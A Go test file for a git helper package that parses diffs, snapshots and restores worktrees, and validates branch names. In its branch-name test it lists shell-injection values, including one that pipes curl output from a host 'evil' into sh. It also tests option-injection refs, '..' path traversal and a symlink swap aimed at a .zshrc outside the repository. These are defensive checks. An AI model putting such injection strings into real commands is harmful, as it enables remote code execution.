package gitx

import (
	"context"
	"errors"
	"fmt"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func TestNormalizeURL(t *testing.T) {
	cases := map[string]string{
		"git@github.com:Me/App.git":                 "github.com/me/app",
		"https://github.com/me/app":                 "github.com/me/app",
		"https://user@github.com/me/app.git/":       "github.com/me/app",
		"ssh://git@gitlab.example.com:2222/g/r.git": "gitlab.example.com/g/r",
		"": "",
	}
	for in, want := range cases {
		if got := NormalizeURL(in); got != want {
			t.Errorf("NormalizeURL(%q) = %q, want %q", in, got, want)
		}
	}
}

const sample = `diff --git a/src/api.ts b/src/api.ts
index 111..222 100644
--- a/src/api.ts
+++ b/src/api.ts
@@ -82,3 +82,4 @@ export function x() {
   const query = parseQuery(req)
-  return csvString(rows)
+  const rows = streamRows(query)
+  return pipe(streamCsv(rows), res)
 }
diff --git a/new.txt b/new.txt
new file mode 100644
index 0000000..e69de29
--- /dev/null
+++ b/new.txt
@@ -0,0 +1 @@
+hello
`

func TestParseDiff(t *testing.T) {
	files := ParseDiff(sample)
	if len(files) != 2 {
		t.Fatalf("files = %d", len(files))
	}
	f := files[0]
	if f.Path != "src/api.ts" || f.Status != "M" || f.Added != 2 || f.Deleted != 1 {
		t.Fatalf("bad file: %+v", f)
	}
	h := f.Hunks[0]
	if h.OldStart != 82 || h.NewStart != 82 || len(h.Lines) != 5 {
		t.Fatalf("bad hunk: %+v", h)
	}
	if h.Lines[2].Kind != "+" || h.Lines[2].New != 83 || h.Lines[1].Old != 83 {
		t.Fatalf("line numbers: %+v", h.Lines)
	}
	if files[1].Status != "A" || files[1].Path != "new.txt" {
		t.Fatalf("new file: %+v", files[1])
	}
}

func TestHunkIDSurvivesLineShift(t *testing.T) {
	a := ParseDiff(sample)[0].Hunks[0]
	shifted := strings.Replace(sample, "@@ -82,3 +82,4 @@", "@@ -90,3 +90,4 @@", 1)
	b := ParseDiff(shifted)[0].Hunks[0]
	if a.ID != b.ID {
		t.Fatalf("hunk id changed with line numbers: %s vs %s", a.ID, b.ID)
	}
	changed := strings.Replace(sample, "+  const rows = streamRows(query)", "+  const rows = other()", 1)
	c := ParseDiff(changed)[0].Hunks[0]
	if a.ID == c.ID {
		t.Fatal("hunk id must change with content")
	}
}

func git(t *testing.T, dir string, args ...string) string {
	t.Helper()
	cmd := exec.Command("git", args...)
	cmd.Dir = dir
	cmd.Env = append(os.Environ(), "GIT_AUTHOR_NAME=t", "GIT_AUTHOR_EMAIL=t@t", "GIT_COMMITTER_NAME=t", "GIT_COMMITTER_EMAIL=t@t")
	out, err := cmd.CombinedOutput()
	if err != nil {
		t.Fatalf("git %v: %s", args, out)
	}
	return strings.TrimSpace(string(out))
}

func TestSnapshotAndRestore(t *testing.T) {
	dir := t.TempDir()
	git(t, dir, "init", "-q", "-b", "main")
	os.WriteFile(filepath.Join(dir, "a.txt"), []byte("one\n"), 0o644)
	os.WriteFile(filepath.Join(dir, ".gitignore"), []byte("ignored\n"), 0o644)
	git(t, dir, "add", ".")
	git(t, dir, "commit", "-qm", "init")

	os.WriteFile(filepath.Join(dir, "a.txt"), []byte("two\n"), 0o644)
	os.WriteFile(filepath.Join(dir, "ignored"), []byte("x"), 0o644)
	sha, err := SnapshotCommit(dir, "snap")
	if err != nil {
		t.Fatal(err)
	}
	if err := UpdateRef(dir, "refs/pekoe/s/prompt-1", sha); err != nil {
		t.Fatal(err)
	}
	// the real index and branch are untouched
	if st := git(t, dir, "status", "--porcelain"); st != "M a.txt" { // unstaged only (leading space trimmed)
		t.Fatalf("index changed: %q", st)
	}
	if log := git(t, dir, "log", "--oneline"); strings.Contains(log, "snap") {
		t.Fatal("snapshot visible in git log")
	}
	if ShowFile(dir, sha, "ignored") != "" {
		t.Fatal("ignored file must not be snapshotted")
	}
	// later work, including a new file, then undo
	os.WriteFile(filepath.Join(dir, "a.txt"), []byte("three\n"), 0o644)
	os.WriteFile(filepath.Join(dir, "new.txt"), []byte("n\n"), 0o644)
	if err := RestoreSnapshot(dir, sha); err != nil {
		t.Fatal(err)
	}
	b, _ := os.ReadFile(filepath.Join(dir, "a.txt"))
	if string(b) != "two\n" {
		t.Fatalf("a.txt = %q", b)
	}
	if _, err := os.Stat(filepath.Join(dir, "new.txt")); !os.IsNotExist(err) {
		t.Fatal("file added after the snapshot should be removed")
	}
	if _, err := os.Stat(filepath.Join(dir, "ignored")); err != nil {
		t.Fatal("ignored files must survive undo")
	}
}

func TestAddExclude(t *testing.T) {
	dir := t.TempDir()
	git(t, dir, "init", "-q")
	if err := AddExclude(dir, ".pekoe/"); err != nil {
		t.Fatal(err)
	}
	AddExclude(dir, ".pekoe/")
	b, _ := os.ReadFile(filepath.Join(dir, ".git", "info", "exclude"))
	if strings.Count(string(b), ".pekoe/") != 1 {
		t.Fatalf("exclude: %q", b)
	}
}

func TestCurrentBranch(t *testing.T) {
	dir := t.TempDir()
	git(t, dir, "init", "-q", "-b", "main")
	// unborn: rev-parse --abbrev-ref HEAD would print "HEAD"
	if got := CurrentBranch(dir); got != "main" {
		t.Fatalf("unborn branch: got %q, want main", got)
	}
	os.WriteFile(filepath.Join(dir, "a.txt"), []byte("one\n"), 0o644)
	git(t, dir, "add", ".")
	git(t, dir, "commit", "-qm", "init")
	git(t, dir, "checkout", "-qb", "feat/x")
	if got := CurrentBranch(dir); got != "feat/x" {
		t.Fatalf("branch: got %q, want feat/x", got)
	}
	git(t, dir, "checkout", "-q", "--detach")
	if got := CurrentBranch(dir); got != "HEAD" {
		t.Fatalf("detached HEAD: got %q, want HEAD", got)
	}
}

func newRepo(t *testing.T, dir string) string {
	t.Helper()
	os.MkdirAll(dir, 0o755)
	git(t, dir, "init", "-q", "-b", "main")
	git(t, dir, "commit", "-q", "--allow-empty", "-m", "init")
	return dir
}

// Two repositories with the same name share ~/worktrees/<name>: a directory
// there is told apart by its common git directory.
func TestCheckWorktreeOf(t *testing.T) {
	a := newRepo(t, filepath.Join(t.TempDir(), "app"))
	b := newRepo(t, filepath.Join(t.TempDir(), "app"))
	wt := filepath.Join(t.TempDir(), "app", "feat-x")
	if err := AddWorktree(b, wt, "feat/x", "main"); err != nil {
		t.Fatal(err)
	}
	if err := CheckWorktreeOf(b, wt); err != nil {
		t.Fatalf("own worktree: %v", err)
	}
	if err := CheckWorktreeOf(a, wt); err != ErrForeignWorktree {
		t.Fatalf("other repository's worktree: %v", err)
	}
	sub := filepath.Join(wt, "sub")
	os.MkdirAll(sub, 0o755)
	if err := CheckWorktreeOf(b, sub); err != ErrNotWorktree {
		t.Fatalf("a directory inside a worktree: %v", err)
	}
	if err := CheckWorktreeOf(a, t.TempDir()); err != ErrNotWorktree {
		t.Fatalf("plain directory: %v", err)
	}
}

// A base that looks like an option is a ref to git, not an option.
func TestAddWorktreeBaseIsNotAnOption(t *testing.T) {
	r := newRepo(t, filepath.Join(t.TempDir(), "app"))
	wt := filepath.Join(t.TempDir(), "wt")
	if err := AddWorktree(r, wt, "nb", "--no-checkout"); err == nil {
		t.Fatal("--no-checkout was taken as an option")
	}
	if _, err := MergeBase(r, "--octopus", "HEAD"); err == nil {
		t.Fatal("merge-base took --octopus as an option")
	}
	if err := CheckRefArg("base", "--upload-pack=x"); err == nil {
		t.Fatal("CheckRefArg accepted a leading '-'")
	}
	if err := CheckRefArg("base", "origin/main"); err != nil {
		t.Fatal(err)
	}
}

// An origin whose last element is ".." (or empty) must not become the
// directory name under ~/worktrees: Join would climb out of it.
func TestRepoNameIsOnePathElement(t *testing.T) {
	dir := newRepo(t, filepath.Join(t.TempDir(), "app"))
	git(t, dir, "remote", "add", "origin", "x:y")
	for _, origin := range []string{"x:..", "https://github.com/a/..", "x:.", "https://github.com/a/../", "..", "x:a/..\\.."} {
		git(t, dir, "remote", "set-url", "origin", origin)
		n := RepoName(dir)
		if !pathElem(n) || n == ".." {
			t.Errorf("origin %q: RepoName = %q", origin, n)
		}
		id, err := RepoID(dir)
		if err != nil || !pathElem(id) {
			t.Errorf("origin %q: RepoID = %q, %v", origin, id, err)
		}
	}
	git(t, dir, "remote", "set-url", "origin", "git@github.com:me/tool.git")
	if n := RepoName(dir); n != "tool" {
		t.Fatalf("RepoName = %q, want tool", n)
	}
}

// Branch names go into [hooks] commands as {{branch}}: a name with shell
// characters is refused before anything is made; ordinary ones pass.
func TestCheckBranchName(t *testing.T) {
	for _, bad := range []string{
		"x$(curl${IFS}-s${IFS}evil|sh)", "x`id`", "a;b", "a|b", "a&b", "it's", `a"b`, `a\b`,
		"a b", "a\tb", "a\nb", "a(b", "a)b", "a{b}", "a<b", "a>b", "a*", "a?", "a[b]", "~a", "a!", "#a", "a\x00b", "a\x7fb", "a\u3000b",
		"-x", "",
		// not a valid git ref (git check-ref-format --branch): refused before
		// a session row, a port or a worktree is made
		"feat/", "/feat", "feat//x", "a..b", ".hidden", "feat/.x", "feat.", "feat/x.lock", "x.lock",
		"a:b", "a^b", "a@{1}", "@", "HEAD",
	} {
		if bad == "" {
			continue
		}
		if err := CheckBranchName(bad); err == nil {
			t.Errorf("%q accepted", bad)
		}
	}
	for _, ok := range []string{"feat/x", "fix/login-safari", "release/1.2", "feat/12-csv_export", "pr-12", "feat/issue-7-csv-export", "user@host", "日本語", "a.b", "v1.2.3", "feat/x.locked", "a@b", "a-.b"} {
		if err := CheckBranchName(ok); err != nil {
			t.Errorf("%q refused: %v", ok, err)
		}
	}
}

// plainGit makes git run with its defaults (core.quotePath=true), not the
// developer's ~/.gitconfig, which may hide quoting bugs.
func plainGit(t *testing.T) {
	t.Setenv("GIT_CONFIG_GLOBAL", "/dev/null")
	t.Setenv("GIT_CONFIG_NOSYSTEM", "1")
}

// Paths with spaces, non-ASCII, tabs: git quotes them ("b/\346...") or puts
// a tab after them (+++ b/sp ace.txt\t); the review needs the real names.
func TestDiffOddPaths(t *testing.T) {
	plainGit(t)
	dir := t.TempDir()
	git(t, dir, "init", "-q", "-b", "main")
	os.WriteFile(filepath.Join(dir, "old 名前.txt"), []byte("same\nsame\nsame\nsame\n"), 0o644)
	os.WriteFile(filepath.Join(dir, "画像.bin"), []byte{0, 1, 2}, 0o644)
	git(t, dir, "add", ".")
	git(t, dir, "commit", "-qm", "init")
	base := git(t, dir, "rev-parse", "HEAD")

	names := []string{"sp ace.txt", "日本語.txt", "tab\tname.txt", `q"uote.txt`}
	for _, n := range names {
		os.WriteFile(filepath.Join(dir, n), []byte("hello\n"), 0o644)
	}
	os.WriteFile(filepath.Join(dir, "画像.bin"), []byte{0, 1, 3}, 0o644)
	git(t, dir, "mv", "old 名前.txt", "新 名前.txt")
	tree, err := SnapshotTree(dir)
	if err != nil {
		t.Fatal(err)
	}
	files, err := Diff(dir, base, tree)
	if err != nil {
		t.Fatal(err)
	}
	got := map[string]FileDiff{}
	for _, f := range files {
		got[f.Path] = f
	}
	for _, n := range names {
		f, ok := got[n]
		if !ok || f.Status != "A" {
			t.Errorf("%q: missing or not added; files: %q", n, keys(got))
			continue
		}
		if ShowFile(dir, tree, n) != "hello\n" {
			t.Errorf("%q: ShowFile empty", n)
		}
	}
	if f, ok := got["画像.bin"]; !ok || !f.Binary {
		t.Errorf("binary 画像.bin missing; files: %q", keys(got))
	}
	if f, ok := got["新 名前.txt"]; !ok || f.Status != "R" || f.OldPath != "old 名前.txt" {
		t.Errorf("rename: %+v; files: %q", f, keys(got))
	}
}

func keys(m map[string]FileDiff) []string {
	var k []string
	for p := range m {
		k = append(k, p)
	}
	return k
}

// undo removes files made after the snapshot, whatever their names.
func TestRestoreSnapshotOddNames(t *testing.T) {
	plainGit(t)
	dir := t.TempDir()
	git(t, dir, "init", "-q", "-b", "main")
	os.WriteFile(filepath.Join(dir, "a.txt"), []byte("one\n"), 0o644)
	git(t, dir, "add", ".")
	git(t, dir, "commit", "-qm", "init")
	sha, err := SnapshotCommit(dir, "snap")
	if err != nil {
		t.Fatal(err)
	}
	names := []string{"日本語.txt", "tab\tname.txt", "sp ace.txt"}
	for _, n := range names {
		os.WriteFile(filepath.Join(dir, n), []byte("x\n"), 0o644)
	}
	if err := RestoreSnapshot(dir, sha); err != nil {
		t.Fatal(err)
	}
	for _, n := range names {
		if _, err := os.Stat(filepath.Join(dir, n)); !os.IsNotExist(err) {
			t.Errorf("%q added after the snapshot survived undo", n)
		}
	}
}

// Quoted names as git prints them without core.quotePath=false.
func TestParseDiffQuoted(t *testing.T) {
	in := "diff --git \"a/\\346\\227\\245.txt\" \"b/\\346\\227\\245.txt\"\n" +
		"new file mode 100644\n--- /dev/null\n+++ \"b/\\346\\227\\245.txt\"\n@@ -0,0 +1 @@\n+x\n" +
		"diff --git \"a/\\347\\224\\273.bin\" \"b/\\347\\224\\273.bin\"\nBinary files \"a/\\347\\224\\273.bin\" and \"b/\\347\\224\\273.bin\" differ\n" +
		"diff --git a/sp ace.txt b/sp ace.txt\n--- a/sp ace.txt\t\n+++ b/sp ace.txt\t\n@@ -1 +1 @@\n-a\n+b\n"
	files := ParseDiff(in)
	want := []string{"日.txt", "画.bin", "sp ace.txt"}
	if len(files) != len(want) {
		t.Fatalf("files = %+v", files)
	}
	for i, w := range want {
		if files[i].Path != w {
			t.Errorf("file %d: path %q, want %q", i, files[i].Path, w)
		}
	}
}

// git puts a tab after a ---/+++ name containing a space.
func TestParseDiffSpaceInName(t *testing.T) {
	in := "diff --git a/sp ace.txt b/sp ace.txt\n--- a/sp ace.txt\t\n+++ b/sp ace.txt\t\n@@ -1 +1 @@\n-a\n+b\n"
	files := ParseDiff(in)
	if len(files) != 1 || files[0].Path != "sp ace.txt" {
		t.Fatalf("files = %+v", files)
	}
}

// The agent swaps a directory for a symlink out of the worktree between
// RestoreSnapshot's diff and its removes: the file outside stays.
func TestRestoreSnapshotDoesNotFollowSwappedSymlink(t *testing.T) {
	dir, outside := t.TempDir(), t.TempDir()
	git(t, dir, "init", "-q", "-b", "main")
	os.WriteFile(filepath.Join(dir, "k.txt"), []byte("k\n"), 0o644)
	git(t, dir, "add", ".")
	git(t, dir, "commit", "-qm", "init")
	sha, err := SnapshotCommit(dir, "snap")
	if err != nil {
		t.Fatal(err)
	}
	victim := filepath.Join(outside, ".zshrc")
	os.WriteFile(victim, []byte("keep me\n"), 0o644)
	os.Mkdir(filepath.Join(dir, "a"), 0o755)
	os.WriteFile(filepath.Join(dir, "a", ".zshrc"), []byte("added\n"), 0o644)
	beforeRemove = func() {
		os.RemoveAll(filepath.Join(dir, "a"))
		if err := os.Symlink(outside, filepath.Join(dir, "a")); err != nil {
			t.Error(err)
		}
	}
	t.Cleanup(func() { beforeRemove = nil })
	_ = RestoreSnapshot(dir, sha)
	if b, err := os.ReadFile(victim); err != nil || string(b) != "keep me\n" {
		t.Fatalf("file outside the worktree: %q, %v", b, err)
	}
}

// SameChange holds for a change rebased onto a newer base (the base moved
// elsewhere in the file, and in another file), and not once the change
// differs: by whitespace, by more lines, or by the same lines in another
// place with the same context (a reviewer's finding: a hash of the diff
// without its hunk headers took those for the same).
func TestSameChangeSurvivesRebase(t *testing.T) {
	isolatedConfig(t, "")
	repo, wt := repoWithWorktree(t, false)
	fn := func(name, extra string) string {
		return "func " + name + "(u User) error {\n\tif err := load(u); err != nil {\n\t\treturn err\n\t}\n" + extra + "\treturn nil\n}\n\n"
	}
	body := func(top, a, b string) string { return top + fn("A", a) + fn("B", b) + fn("C", "") }
	commit := func(dir, file, content, msg string) string {
		os.WriteFile(filepath.Join(dir, file), []byte(content), 0o644)
		gitT(t, dir, "add", "-A")
		gitT(t, dir, "commit", "-q", "--no-gpg-sign", "-m", msg)
		return gitT(t, dir, "rev-parse", "HEAD")
	}
	auth := "\tauthorize(u)\n"
	commit(repo, "a.go", body("", "", ""), "base")
	gitT(t, wt, "rebase", "-q", "main")
	reviewed := commit(wt, "a.go", body("", auth, ""), "feat")

	// main moves: a line far from the change, and another file
	commit(repo, "a.go", body("// top\n", "", ""), "main moves")
	commit(repo, "b.txt", "b\n", "another file")
	gitT(t, wt, "rebase", "-q", "main")
	rebased := gitT(t, wt, "rev-parse", "HEAD")
	if rebased == reviewed {
		t.Fatal("the rebase did not move HEAD")
	}
	check := func(name, head string, want bool) {
		t.Helper()
		if got, err := SameChange(wt, reviewed, head, "main"); err != nil || got != want {
			t.Errorf("%s: SameChange = %v, %v; want %v", name, got, err, want)
		}
	}
	check("rebased", rebased, true)
	check("itself", reviewed, true)
	if got, err := SameChange(wt, reviewed[:7], rebased, "main"); err != nil || !got {
		t.Errorf("short sha: %v, %v", got, err)
	}
	// the same line in B instead of A: the same diff text, another place
	gitT(t, wt, "checkout", "-q", "-b", "elsewhere", "main")
	check("elsewhere", commit(wt, "a.go", body("// top\n", "", auth), "elsewhere"), false)
	check("whitespace", commit(wt, "a.go", body("// top\n", "\tauthorize(u) \n", ""), "ws"), false)
	check("more", commit(wt, "a.go", body("// top\n", auth, auth), "more"), false)
	// a head pekoed has no object for, and a reviewed commit that changes nothing
	if _, err := SameChange(wt, reviewed, strings.Repeat("ab", 20), "main"); err == nil {
		t.Error("an unknown head compared")
	}
	if main := gitT(t, repo, "rev-parse", "main"); true {
		if got, err := SameChange(wt, main, main, "main"); err != nil || got {
			t.Errorf("nothing reviewed: %v, %v", got, err)
		}
	}
}

// pekoe land rebases a change that adds lines where the new base added
// lines too (two tests appended to the end of one file, PR #223): git
// cannot replay it without a conflict, and the agent kept both. That head
// is still the reviewed change: both additions whole, nothing else. A
// resolution that does more (edits a kept side, drops one, mixes two
// edits of one line, keeps a file the other side deleted) is not.
func TestSameChangeBothAddedAtOnePlace(t *testing.T) {
	isolatedConfig(t, "")
	repo, wt := repoWithWorktree(t, false)
	commit := func(dir, file, content, msg string) string {
		t.Helper()
		if content == "" {
			gitT(t, dir, "rm", "-q", file)
		} else {
			os.WriteFile(filepath.Join(dir, file), []byte(content), 0o644)
			gitT(t, dir, "add", "-A")
		}
		gitT(t, dir, "commit", "-q", "--no-gpg-sign", "-m", msg)
		return gitT(t, dir, "rev-parse", "HEAD")
	}
	fn := func(name string) string { return "\nfunc " + name + "() {\n\tcheck()\n}\n" }
	top := "package a\n\nfunc A() {\n\tcheck()\n}\n"
	commit(repo, "a.go", top, "base")
	commit(repo, "c.txt", "one\ntwo\n", "base 2")
	gitT(t, wt, "rebase", "-q", "main")
	reviewed := commit(wt, "a.go", top+fn("Ours"), "feat")
	commit(repo, "a.go", top+fn("Main"), "main adds at the same place")
	main := gitT(t, repo, "rev-parse", "main")
	// a head on main with a.go (and c.txt) as given
	head := func(name, a, c string) string {
		t.Helper()
		gitT(t, wt, "checkout", "-q", "-B", name, main)
		commit(wt, "a.go", a, name)
		if c != "" {
			commit(wt, "c.txt", c, name+" c")
		}
		return gitT(t, wt, "rev-parse", "HEAD")
	}
	check := func(name, h string, want bool) {
		t.Helper()
		if got, err := SameChange(wt, reviewed, h, "main"); err != nil || got != want {
			t.Errorf("%s: SameChange = %v, %v; want %v", name, got, err, want)
		}
	}
	check("main first", head("main-first", top+fn("Main")+fn("Ours"), ""), true)
	check("ours first", head("ours-first", top+fn("Ours")+fn("Main"), ""), true)
	check("a kept side edited", head("edited", top+fn("Main")+fn("Ours2"), ""), false)
	check("main's dropped", head("dropped", top+fn("Ours"), ""), false)
	check("both kept, and more elsewhere", head("more", top+fn("Main")+fn("Ours"), "one\ntwo\nthree\n"), false)

	// both sides changed one line: a resolution that mixes them is new text
	gitT(t, wt, "checkout", "-q", "-B", "edit", main)
	reviewedEdit := commit(wt, "c.txt", "one\nTWO\n", "edit")
	commit(repo, "c.txt", "one\ntwo!\n", "main edits the same line")
	main2 := gitT(t, repo, "rev-parse", "main")
	gitT(t, wt, "checkout", "-q", "-B", "edit-head", main2)
	mixed := commit(wt, "c.txt", "one\nTWO!\n", "mixed")
	if got, err := SameChange(wt, reviewedEdit, mixed, "main"); err != nil || got {
		t.Errorf("mixed edits: SameChange = %v, %v; want false", got, err)
	}
	// main deleted the file the change added to
	gitT(t, wt, "checkout", "-q", "-B", "del", main2)
	reviewedDel := commit(wt, "c.txt", "one\ntwo!\nthree\n", "append")
	commit(repo, "c.txt", "", "main deletes c.txt")
	gitT(t, wt, "checkout", "-q", "-B", "del-head", gitT(t, repo, "rev-parse", "main"))
	kept := commit(wt, "c.txt", "one\ntwo!\nthree\n", "kept")
	if got, err := SameChange(wt, reviewedDel, kept, "main"); err != nil || got {
		t.Errorf("modify/delete: SameChange = %v, %v; want false", got, err)
	}
	// the reviewed change adds lines that look like conflict markers: a
	// head that drops them must not pass as "both kept" (a reviewer's
	// finding: the markers were read by prefix only), nor does one that
	// keeps them (git's markers and the file's cannot be told apart)
	mkBase := commit(repo, "m.txt", "a\nb\n", "m")
	gitT(t, wt, "checkout", "-q", "-B", "mk", mkBase)
	reviewedMk := commit(wt, "m.txt", "a\nb\nX\n>>>>>>> z\nM\n<<<<<<< w\n||||||| q\n=======\nY\n", "markers")
	commit(repo, "m.txt", "a\nb\nT\n", "main appends")
	mainMk := gitT(t, repo, "rev-parse", "main")
	for name, body := range map[string]string{
		"lines dropped":       "a\nb\nT\nX\nM\nY\n",
		"lines dropped, swap": "a\nb\nX\nT\nM\nY\n",
		"both kept":           "a\nb\nT\nX\n>>>>>>> z\nM\n<<<<<<< w\n||||||| q\n=======\nY\n",
	} {
		gitT(t, wt, "checkout", "-q", "-B", "mk-head", mainMk)
		h := commit(wt, "m.txt", body, name)
		if got, err := SameChange(wt, reviewedMk, h, "main"); err != nil || got {
			t.Errorf("markers, %s: SameChange = %v, %v; want false", name, got, err)
		}
	}
}

// keepBoth reads only the diff3 hunks git writes: a base side with lines,
// a marker out of place or no hunk at all is not two additions.
func TestKeepBoth(t *testing.T) {
	l := [3]string{"x", "b", "y"}
	hunk := "a\n<<<<<<< x\no\n||||||| b\n=======\nt\n>>>>>>> y\nz\n"
	if o, th, ok := keepBoth(hunk, l); !ok || o != "a\no\nt\nz\n" || th != "a\nt\no\nz\n" {
		t.Errorf("hunk: %q %q %v", o, th, ok)
	}
	for _, s := range []string{
		"a\nb\n", // no conflict
		"<<<<<<< x\no\n||||||| b\nwas\n=======\nt\n>>>>>>> y\n", // the base side has lines
		"<<<<<<< x\no\n=======\nt\n>>>>>>> y\n",                 // not diff3
		"<<<<<<< x\no\n||||||| b\n=======\nt\n=======\n>>>>>>> y\n",
		"<<<<<<< x\no\n||||||| b\n=======\nt\n", // no end
		"=======\n",
		"a\n<<<<<<< other\no\n||||||| b\n=======\nt\n>>>>>>> y\nz\n", // another label
	} {
		if _, _, ok := keepBoth(s, l); ok {
			t.Errorf("%q: ok", s)
		}
	}
}

// diff.suppressBlankEmpty: git prints a blank context line as "" (no
// leading space). Inside a hunk it is a context line; after the hunk's
// lines (the end of the output) nothing is added.
func TestParseDiffSuppressBlankEmpty(t *testing.T) {
	in := "diff --git a/b.txt b/b.txt\n--- a/b.txt\n+++ b/b.txt\n@@ -1,3 +1,3 @@\n a\n\n-b\n+B\n"
	fs := ParseDiff(in)
	if len(fs) != 1 || len(fs[0].Hunks) != 1 {
		t.Fatalf("%+v", fs)
	}
	var got []string
	for _, l := range fs[0].Hunks[0].Lines {
		got = append(got, fmt.Sprintf("%s%s %d/%d", l.Kind, l.Text, l.Old, l.New))
	}
	if want := []string{" a 1/1", "  2/2", "-b 3/0", "+B 0/3"}; strings.Join(got, "|") != strings.Join(want, "|") {
		t.Errorf("lines %q, want %q", got, want)
	}
}

// RunStream: read takes git's stdout as it comes; when it stops early, git
// is stopped and that is not an error; git's own failure still is.
func TestRunStream(t *testing.T) {
	dir := t.TempDir()
	git(t, dir, "init", "-q", "-b", "main")
	os.WriteFile(filepath.Join(dir, "a.txt"), []byte(strings.Repeat("line\n", 200_000)), 0o644)
	git(t, dir, "add", ".")
	git(t, dir, "commit", "-qm", "init")
	var head [16]byte
	err := RunStream(context.Background(), dir, nil, func(r io.Reader) error {
		_, err := io.ReadFull(r, head[:])
		return err
	}, "show", "HEAD:a.txt")
	if err != nil || string(head[:]) != "line\nline\nline\nl" {
		t.Errorf("stopped early: %v %q", err, head)
	}
	var all int64
	err = RunStream(context.Background(), dir, nil, func(r io.Reader) error {
		var err error
		all, err = io.Copy(io.Discard, r)
		return err
	}, "show", "HEAD:a.txt")
	if err != nil || all != 1_000_000 {
		t.Errorf("read to the end: %d %v", all, err)
	}
	err = RunStream(context.Background(), dir, nil, func(r io.Reader) error {
		_, err := io.Copy(io.Discard, r)
		return err
	}, "show", "HEAD:nope")
	var ge *Error
	if !errors.As(err, &ge) || !strings.Contains(ge.Stderr, "nope") {
		t.Errorf("git's failure: %v", err)
	}
}

// ReadDiff: a line longer than the reader's buffer is cut at lineMax (and
// marked); keep's refusals are counted, and a hunk with none kept is gone.
func TestReadDiff(t *testing.T) {
	in := "diff --git a/x b/x\n--- a/x\n+++ b/x\n@@ -1 +1,2 @@\n-" + strings.Repeat("é", 100_000) + "\n+a\n+b\n@@ -9 +10 @@\n-c\n+d\n"
	n := 0
	fs, skipped, err := ReadDiff(strings.NewReader(in), 10, func(Line) bool { n++; return n <= 2 })
	if err != nil || len(fs) != 1 || len(fs[0].Hunks) != 1 || skipped != 3 || fs[0].Added != 3 || fs[0].Deleted != 2 {
		t.Fatalf("%+v %d %v", fs, skipped, err)
	}
	ls := fs[0].Hunks[0].Lines
	if len(ls) != 2 || !ls[0].Cut || ls[0].Text != strings.Repeat("é", 5) || ls[1].Cut || ls[1].Text != "a" || ls[1].New != 1 {
		t.Errorf("lines %+v", ls)
	}
}

// ReadDiff: a last line without its "\n" (the reader was stopped in the
// middle of it) is marked cut.
func TestReadDiffStoppedMidLine(t *testing.T) {
	fs, _, err := ReadDiff(strings.NewReader("diff --git a/x b/x\n--- a/x\n+++ b/x\n@@ -0,0 +1,2 @@\n+whole\n+par"), 0, nil)
	if err != nil || len(fs) != 1 {
		t.Fatalf("%+v %v", fs, err)
	}
	ls := fs[0].Hunks[0].Lines
	if len(ls) != 2 || ls[0].Cut || !ls[1].Cut || ls[1].Text != "par" {
		t.Errorf("lines %+v", ls)
	}
}

// A git worktree add running alongside leaves a linked worktree's admin
// directory half written for a moment (commondir created, not yet written),
// and git worktree list dies on it. Worktrees reads the list again; a
// directory that stays broken is still an error, after the retries.
func TestWorktreesRereadsHalfWrittenAdminDir(t *testing.T) {
	r := newRepo(t, filepath.Join(t.TempDir(), "app"))
	wt := filepath.Join(t.TempDir(), "feat-x")
	if err := AddWorktree(r, wt, "feat/x", "main"); err != nil {
		t.Fatal(err)
	}
	cd := filepath.Join(r, ".git", "worktrees", "feat-x", "commondir")
	whole, err := os.ReadFile(cd)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(cd, nil, 0o644); err != nil {
		t.Fatal(err)
	}
	if _, err := Run(r, "worktree", "list", "--porcelain"); err == nil {
		t.Fatal("git worktree list read an empty commondir: the test no longer stands for the race")
	}

	sleeps := 0
	worktreesSleep = func(time.Duration) {
		sleeps++
		if sleeps == 2 { // git worktree add writes it
			os.WriteFile(cd, whole, 0o644)
		}
	}
	t.Cleanup(func() { worktreesSleep = time.Sleep })
	wts, err := Worktrees(r)
	if err != nil {
		t.Fatalf("Worktrees while the admin directory is half written: %v", err)
	}
	if len(wts) != 2 || wts[1].Branch != "feat/x" || sleeps != 2 {
		t.Fatalf("worktrees = %+v after %d waits", wts, sleeps)
	}

	os.WriteFile(cd, nil, 0o644)
	sleeps = 0
	worktreesSleep = func(time.Duration) { sleeps++ }
	if _, err := Worktrees(r); err == nil || !strings.Contains(err.Error(), "commondir") || sleeps != len(worktreesRetry) {
		t.Fatalf("a directory that stays broken: err = %v after %d waits", err, sleeps)
	}
	// any other failure is returned at once
	sleeps = 0
	if _, err := Worktrees(t.TempDir()); err == nil || sleeps != 0 {
		t.Fatalf("not a repository: err = %v after %d waits", err, sleeps)
	}
}
